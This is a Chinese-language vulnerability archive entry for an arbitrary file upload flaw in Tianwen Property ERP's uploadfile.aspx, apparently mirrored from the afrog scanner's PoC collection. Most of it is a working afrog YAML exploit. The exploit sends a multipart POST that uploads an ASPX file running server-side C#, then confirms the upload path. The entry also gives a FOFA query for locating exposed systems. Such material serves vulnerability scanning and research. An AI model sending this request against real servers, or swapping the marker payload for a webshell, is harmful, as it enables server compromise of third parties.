---
title: 'tianwenwuye-erp-uploadfile-aspx-anyfile-upload: 天问物业ERP系统 uploadfile.aspx 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 天问
product: 天问物业ERP系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tianwenwuye-erp-uploadfile-aspx-anyfile-upload.yaml
biupoc_url: https://poc.biu.life/ti/XlDuC4MoeoHdZssJueDXoehIgRH7YjyIgTWdWusjooiYFqyBZeOi0nyUlo_KOo5OgHdQclDr7_IkOZ-VETcLfiHd72vb6WgmLzdnk7XWfc6Ux9ctQjY6ZvuvL7xYwiaXNxO7F0l3SzTovYGqxr_v2WyrNGS7vJ1WhQ
references:
- https://www.ddpoc.com/DVB-2023-4274.html
- https://www.ddpoc.com/DVB-2023-5716.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9F/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9FContractDownLoad%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.gitlink.org.cn/dnrops/2024-HW-PocLib
- https://github.com/Nriver/wy876-POC
- https://blog.csdn.net/qq_33331244/article/details/140660578
- https://cn-sec.com/archives/3086020.html
- https://gitee.com/hxyue/POC1
- https://cloud.tencent.com/developer/article/2440726
---

# tianwenwuye-erp-uploadfile-aspx-anyfile-upload: 天问物业ERP系统 uploadfile.aspx 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XlDuC4MoeoHdZssJueDXoehIgRH7YjyIgTWdWusjooiYFqyBZeOi0nyUlo_KOo5OgHdQclDr7_IkOZ-VETcLfiHd72vb6WgmLzdnk7XWfc6Ux9ctQjY6ZvuvL7xYwiaXNxO7F0l3SzTovYGqxr_v2WyrNGS7vJ1WhQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：天问物业ERP系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

成都天问互联科技有限公司以软件开发和技术服务为基础，建立物业ERP应用系统，向物管公司提供旨在降低成本、保障品质、提升效能为目标的智慧物管整体解决方案，实现物管公司的管理升级；以平台搭建和资源整合为基础，建立社区O2O服务平台，向物管公司提供旨在完善服务、方便业主、增加收益为目标的智慧小区综合服务平台，实现物业公司的服务转型。天问物业ERP系统 uploadfile.aspx存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件至服务器，导致服务器失陷。fofa-query: body="天问物业ERP系统"

## PoC

```yaml
id: tianwenwuye-erp-uploadfile-aspx-anyfile-upload

info:
  name: 天问物业ERP系统 uploadfile.aspx 任意文件上传漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |
    成都天问互联科技有限公司以软件开发和技术服务为基础，建立物业ERP应用系统，向物管公司提供旨在降低成本、保障品质、提升效能为目标的智慧物管整体解决方案，实现物管公司的管理升级；以平台搭建和资源整合为基础，建立社区O2O服务平台，向物管公司提供旨在完善服务、方便业主、增加收益为目标的智慧小区综合服务平台，实现物业公司的服务转型。天问物业ERP系统 uploadfile.aspx存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件至服务器，导致服务器失陷。
    fofa-query: body="天问物业ERP系统"
  reference:
    - https://www.s9h.cn/5800.html
    
set:
    datepath: year(0) + "/" + month(0)
    rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /HM/M_Main/uploadfile.aspx
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
          ------WebKitFormBoundary{{rboundary}}\r\n\
          Content-Disposition: form-data; name=\"__VIEWSTATE\"\r\n\
          \r\n\
          /wEPDwUKLTg1NDU3MTA4OQ9kFgICAQ8WAh4HZW5jdHlwZQUTbXVsdGlwYXJ0L2Zvcm0tZGF0YWRk70CKfgUcso35StfmoNB/ObwwU8W4qvmgqa52HxmqsU0=\r\n\
          ------WebKitFormBoundary{{rboundary}}\r\n\
          Content-Disposition: form-data; name=\"__VIEWSTATEGENERATOR\"\r\n\
          \r\n\
          DE1005D5\r\n\
          ------WebKitFormBoundary{{rboundary}}\r\n\
          Content-Disposition: form-data; name=\"__EVENTVALIDATION\"\r\n\
          \r\n\
          /wEdAAIk02sIXo/TRIPUygBB64GvmW/ynBkkkA2xI95ik8Vs4GXPPWvIYnA84468jdc5Wr+nrufsSY+RKtcm7vKIotDs\r\n\
          ------WebKitFormBoundary{{rboundary}}\r\n\
          Content-Disposition: form-data; name=\"BtnSave\"\r\n\
          \r\n\
          确定上传\r\n\
          ------WebKitFormBoundary{{rboundary}}\r\n\
          Content-Disposition: form-data; name=\"upload_img\"; filename=\"1.aspx\"\r\n\
          Content-Type: application/octet-stream\r\n\
          \r\n\
          <%@Page Language=\"C#\"%>\r\n\
          <%Response.Write(System.Text.Encoding.GetEncoding(65001).GetString(System.Convert.FromBase64String(\"MHhvbGQ2\"))); System.IO.File.Delete(Request.PhysicalPath);%>\r\n\
          \r\n\
          ------WebKitFormBoundary{{rboundary}}"
    expression: response.status == 200 && response.body.bcontains(bytes('/HM/M_Main/OAUpLoadFile/'+datepath))
expression: r0()
```

独立文件：[`pocs/2025/2025_tianwenwuye-erp-uploadfile-aspx-anyfile-upload-天问物业erp系统-uploadfile-aspx-任意文件上传漏洞.yaml`](../../pocs/2025/2025_tianwenwuye-erp-uploadfile-aspx-anyfile-upload-天问物业erp系统-uploadfile-aspx-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tianwenwuye-erp-uploadfile-aspx-anyfile-upload.yaml
- https://www.ddpoc.com/DVB-2023-4274.html
- https://www.ddpoc.com/DVB-2023-5716.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9F/%E5%A4%A9%E9%97%AE%E7%89%A9%E4%B8%9AERP%E7%B3%BB%E7%BB%9FContractDownLoad%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.gitlink.org.cn/dnrops/2024-HW-PocLib
- https://github.com/Nriver/wy876-POC
- https://blog.csdn.net/qq_33331244/article/details/140660578
- https://cn-sec.com/archives/3086020.html
- https://gitee.com/hxyue/POC1
- https://cloud.tencent.com/developer/article/2440726
